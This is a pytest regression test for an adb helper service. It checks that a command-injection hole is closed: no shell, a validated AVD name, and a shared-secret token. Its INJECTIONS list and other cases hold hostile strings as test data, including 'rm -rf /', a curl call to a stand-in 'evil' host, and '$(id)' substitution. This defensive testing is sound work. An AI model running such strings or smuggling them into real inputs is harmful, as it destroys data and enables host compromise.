"""The eval helper must not be a shell on the host (issue #15).

``adb_client.py`` runs inside a ``--privileged`` container and accepts an adb
command string over HTTP. The first version checked ``startswith("adb")`` and
then ran the rest through ``shell=True``, so ``adb shell; <anything>`` executed
on the host if the published port was reachable. These tests pin the three
things that stop it: no shell, a validated AVD name, and a shared secret.
"""
import importlib
import os
import sys

import pytest

pytest.importorskip("flask")

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, ROOT)


@pytest.fixture()
def helper(monkeypatch):
    monkeypatch.setenv("ADB_HELPER_TOKEN", "s3cret")
    sys.modules.pop("adb_client", None)
    module = importlib.import_module("adb_client")
    yield module
    sys.modules.pop("adb_client", None)


INJECTIONS = [
    "adb shell; rm -rf /",
    "adb shell && curl http://evil",
    "adb shell $(id)",
    "adb shell `id`",
    "adb shell | tee /tmp/x",
    "adb shell > /etc/passwd",
    "adb shell\nid",
]


@pytest.mark.parametrize("command", INJECTIONS)
def test_shell_metacharacters_are_refused(helper, command):
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command(command)


def test_something_that_is_not_adb_is_refused(helper):
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command("rm -rf /")
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command("")


def test_a_normal_command_becomes_an_argv(helper):
    argv = helper.split_adb_command("adb -s emulator-5554 shell getprop init.svc.bootanim")
    assert argv[0] == helper.ADB_BIN
    assert argv[1:] == ["-s", "emulator-5554", "shell", "getprop", "init.svc.bootanim"]


def test_the_command_runs_without_a_shell(helper, monkeypatch):
    seen = {}

    class FakeResult:
        returncode = 0
        stdout = "ok"
        stderr = ""

    def fake_run(argv, **kwargs):
        seen["argv"] = argv
        seen["shell"] = kwargs.get("shell", False)
        return FakeResult()

    monkeypatch.setattr(helper.subprocess, "run", fake_run)
    assert helper.EmulatorController.execute_adb("adb devices") == "ok"
    assert seen["argv"] == [helper.ADB_BIN, "devices"]
    assert seen["shell"] is False


def test_an_avd_name_cannot_be_an_emulator_option(helper):
    assert helper.validate_avd_name("Pixel_7_Pro_API_33") == "Pixel_7_Pro_API_33"
    for bad in ("-rf", "../x", "a;b", "", "  "):
        with pytest.raises(helper.UnsafeCommand):
            helper.validate_avd_name(bad)


def test_routes_need_the_shared_secret(helper):
    client = helper.app.test_client()
    assert client.post("/execute", json={"command": "adb devices"}).status_code == 401
    assert client.post("/execute", json={"command": "adb devices"},
                       headers={"X-ADB-Token": "wrong"}).status_code == 401


def test_routes_reject_unsafe_input_when_authorised(helper):
    client = helper.app.test_client()
    headers = {"X-ADB-Token": "s3cret"}
    injected = client.post("/execute", json={"command": "adb shell; id"}, headers=headers)
    assert injected.status_code == 400
    bad_avd = client.post("/start", json={"avd_name": "-rf"}, headers=headers)
    assert bad_avd.status_code == 400
